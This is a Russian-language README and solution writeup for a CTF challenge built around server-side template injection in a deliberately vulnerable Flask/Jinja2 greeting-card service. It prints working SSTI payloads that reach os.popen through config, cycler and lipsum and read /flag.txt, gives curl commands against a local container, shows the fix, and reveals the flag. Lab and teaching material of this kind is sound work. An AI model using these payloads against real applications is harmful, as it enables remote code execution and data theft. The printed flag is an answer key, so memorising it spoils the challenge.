# Скоро новый год — SSTI в Jinja2 (средняя)

## Описание

Скоро новый год. Пора сделать открытку, сервис сгенерирует тебе открытку.
Флаг лежит в `/flag.txt`.

## Запуск

```bash
docker build -t newyear-ssti .
docker run --rm -p 8080:8080 newyear-ssti
# http://localhost:8080
```

или

```bash
docker compose up --build
```

Стек: Python 3.12 + Flask 3.0 + Jinja2.

## Возможности приложения

- `GET /` — мастерская: форма и статичный пример открытки.
- `POST /preview` — собирает и показывает готовую открытку по кнопке.
- `GET /gallery` — примеры открыток.
- `GET /about` — описание сервиса.
- `GET /health` — health-check.

Карточка создаётся только после отправки формы. Отдельного live-режима нет.

В HTML-комментарии страницы указано, что шаблоны собираются на Jinja2:

```html
<!-- Шаблонизатор: Jinja2 -->
```

## Уязвимость

В `build_card()` пользовательские `name` и `message` вставляются в шаблон
**до** компиляции:

```python
source = CARD_TEMPLATE.format(
    style=style_key,
    icon=meta["icon"],
    occasion=meta["label"],
    name=name,          # пользовательский ввод
    message=message,    # пользовательский ввод
)
return render_template_string(source)
```

`str.format` подставляет строки как есть, а `render_template_string` затем
компилирует получившийся текст как Jinja2-шаблон. Любые `{{ ... }}` в имени или
тексте выполняются на сервере. Sandbox не используется.

## Разведка

1. Ввести в имя получателя `{{7*7}}`, нажать «Открыть открытку» — на странице
   `/preview` появится `49` вместо текста. Значит сервер исполняет ввод как
   шаблон.
2. Проверить доступ к объектам Python через `config` / `cycler` / `lipsum`.

## Решение (writeup)

### Шаг 1. Подтвердить SSTI

В поле «Имя получателя»:

```
{{7*7}}
```

После нажатия кнопки открытка показывает `49`.

### Шаг 2. Прочитать флаг

Полезная нагрузка через глобальный объект `config` (доступен в контексте Flask):

```
{{ config.__class__.__init__.__globals__['os'].popen('cat /flag.txt').read() }}
```

Эквиваленты:

```
{{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}
{{ lipsum.__globals__['os'].popen('cat /flag.txt').read() }}
```

`cat` в `python:3.12-slim` есть (coreutils), но если бы не было — сработает
`open('/flag.txt').read()` через `__builtins__`.

### Шаг 3. Забрать флаг

На странице `/preview` вместо имени отобразится содержимое `/flag.txt`:

```
RCPISS{sst1_t0_rce_1nj3ct10n}
```

### Проверка через curl

```bash
# подтверждение SSTI: в ответе будет 49
curl -s -X POST http://localhost:8080/preview \
  --data-urlencode 'name={{7*7}}' \
  --data-urlencode 'message=x' \
  --data-urlencode 'occasion=birthday' \
  --data-urlencode 'style=midnight' \
  | grep -o 'ecard__name">[^<]*' | head -1

# чтение флага
curl -s -X POST http://localhost:8080/preview \
  --data-urlencode 'name={{ config.__class__.__init__.__globals__["os"].popen("cat /flag.txt").read() }}' \
  --data-urlencode 'message=Привет' \
  --data-urlencode 'occasion=anniversary' \
  --data-urlencode 'style=emerald' \
  | grep -o 'RCPISS{[^}]*}' | head -1
```

## Почему это работает

- **Конкатенация ввода в шаблон** — ввод становится частью кода шаблона, а не
  данными. Правильно — передавать его как переменную: `{{ name }}` + `name=name`.
- **`render_template_string` без песочницы** — стандартный `Environment`
  предоставляет `config`, `cycler`, `lipsum`, `self`, а через `__globals__`
  доступен модуль `os`.
- **Флаг в `/flag.txt`** — вне webroot, поэтому нужен именно RCE/чтение файла,
  а не обход статики.

## Флаг

`RCPISS{sst1_t0_rce_1nj3ct10n}`
